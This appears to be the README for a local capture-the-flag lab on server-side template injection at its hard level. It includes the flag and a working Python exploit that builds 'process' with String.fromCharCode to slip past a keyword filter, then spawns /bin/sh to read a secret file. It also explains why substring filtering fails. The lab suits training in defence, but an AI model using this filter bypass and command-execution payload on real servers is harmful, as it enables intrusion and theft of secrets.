# Server-Side Template Injection (SSTI) — Hard

**Category:** 06-injection
**Flag:** `FLAG{ssti_hard_ok}`

## Objective

The filter now strips quotes, backticks, and whitespace before
checking for "process" — the concatenation trick is genuinely closed.
A string that's only assembled AFTER the filter runs was never
something a substring check could catch.

## Run

```bash
./run.sh   # port 14403
```

## Curl / Python

```python
import json, urllib.request

cwd = "<absolute path to this lab's hard/ directory>"
prop = "String.fromCharCode(112,114,111,99,101,115,115)"   # spells "process" at RUNTIME
expr = (f"this[{prop}].binding('spawn_sync').spawn({{"
        "file:'/bin/sh',args:['/bin/sh','-c','cat secret.txt'],"
        f"cwd:'{cwd}',"
        "stdio:[{type:'pipe',readable:true,writable:false},"
        "{type:'pipe',readable:false,writable:true},"
        "{type:'pipe',readable:false,writable:true}]"
        "}).output[1].toString()")
body = json.dumps({"template": "{{" + expr + "}}"}).encode()
req = urllib.request.Request("http://localhost:14403/api/render", data=body,
                              headers={"Content-Type": "application/json"}, method="POST")
print(urllib.request.urlopen(req).read().decode())
```

## The Bug

```js
const flattened = expr.replace(/['"`\s+]/g, '').toLowerCase();   // ✅ closes concatenation
if (flattened.includes('process')) return '[blocked...]';
```

`String.fromCharCode(112,114,111,99,101,115,115)` evaluates to the
string `"process"` — but that word never appears anywhere in what you
actually submitted. No amount of stripping or flattening the SUBMITTED
TEXT can catch a value that doesn't exist until the code runs. Static
substring filtering can never fully defend against a dynamic language
that can construct strings at runtime.
